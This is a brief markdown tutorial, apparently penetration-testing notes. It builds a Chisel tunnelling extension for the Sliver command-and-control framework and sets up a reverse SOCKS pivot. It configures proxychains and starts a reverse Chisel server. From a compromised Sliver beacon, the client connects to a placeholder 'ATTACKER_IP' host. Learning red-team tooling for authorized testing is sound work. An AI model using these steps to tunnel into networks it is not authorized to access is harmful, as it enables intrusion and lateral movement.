# Chisel

### 1) Install compiler

(Optional)

```
sudo apt install mingw-w64
```

### 2) Clone forked chisel project

```
git clone https://github.com/MrAle98/chisel
```

### 3) Create a Chisel directory in the sliver extensions

```
cd chisel/
```
```
mkdir ~/.sliver-client/extensions/chisel
```
```
cp extension.json ~/.sliver-client/extensions/chisel
```
```
make windowsdll_64
```
```
make windowsdll_32
```
```
cp chisel.x64.dll ~/.sliver-client/extensions/chisel/
```
```
cp chisel.x86.dll ~/.sliver-client/extensions/chisel/
```

### 4) Exit the sliver-client CLI and restart it for changes to take effect

```
sliver (BEACON) > chisel
```

### 5) Make configurational changes to proxychains.conf file by changing the port from 9050 to 1080

```
sudo sh -c 'sed -i s/socks4/socks5/g /etc/proxychains.conf && sed -i s/9050/1080/g /etc/proxychains.conf'
```

### 6) Start chisel as a server on our machine

```
chisel server --reverse -p 1337 -v --socks5
```

### 7) On Sliver, connect to our server

```
chisel client ATTACKER_IP:1337 R:socks
```

### 8) GG!
